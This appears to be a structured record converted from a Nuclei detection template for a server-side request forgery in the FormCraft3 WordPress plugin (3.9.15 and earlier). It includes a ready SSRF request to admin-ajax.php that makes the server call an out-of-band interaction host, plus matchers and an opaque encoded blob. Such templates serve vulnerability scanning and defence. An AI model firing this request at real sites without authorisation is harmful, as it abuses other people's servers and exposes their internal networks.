# Slot: 7f1bd38af1a6cc2f
## Domain
security/nuclei/high

## Invariant
FormCraft3 <= 3.9.15 - Server-Side Request Forgery

## Context
tags: cve, cve2026, wp, wp-plugin, wordpress, formcraft3, ssrf, subtlewebinc, vkev, oast
cwe: CWE-918
provenance: nuclei-templates/http/cves/2026/CVE-2026-65442.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}']
- mimic:http_request method=GET paths=['{{BaseURL}}/wp-admin/admin-ajax.php?action=formcraft3_get&URL=https://{{interactsh-url}}']

## Gate
- word part=body values=['/wp-content/plugins/formcraft3/'] cond=or
- word part=interactsh_protocol values=['http'] cond=or
- word part=interactsh_request values=['User-Agent: WordPress'] cond=or

## Embedding
8ur47xX0A/33BQfx+gUEBvQHCQ4XBQv07ffy9vrTEO756xL3+PEFB/wE9Pfy9hEMC/UF9wUTEfogD/cFAf7dDA8cBubx++v9ABIQEQD7//DxCP/3+vv7GRn08N8b9+MJHATpf+sG9vAT/+7zAQD+BATs+AL8BPYD/fgf+gYHDhscGf4N/wAF//78FfTwCe/38g7yCAD0+ivpA/wPCfoC/RD1AzUG1f4OAfz8AAf2+AL6ChMN/gj0EwL3+P0TD+P75/4SDPn4DOUmB/wO5wIF9QQG6gMGBe0D6BUEB9nr6JT1BP358gsC8gsUGPrlCAAW6wMB8/X28g0FNQQF4/oM/9cM/fwL/xH6AQDmFPf/+g8YEAoOFA377fT1AA358fAEBwXxM+TtIA3yBg/n9Q8FAwoJ9gUJ6g4fBADs6ecc658JGCIB8wrr6Pb1Evn7CBMH7hL99wZCD/v6Ag8M/uf2JwEI+/n9/vn3A/UL9voFCBsDBgv+/w8SAvD6Egb7CxXz

## Metadata
- source: marked
- severity: high
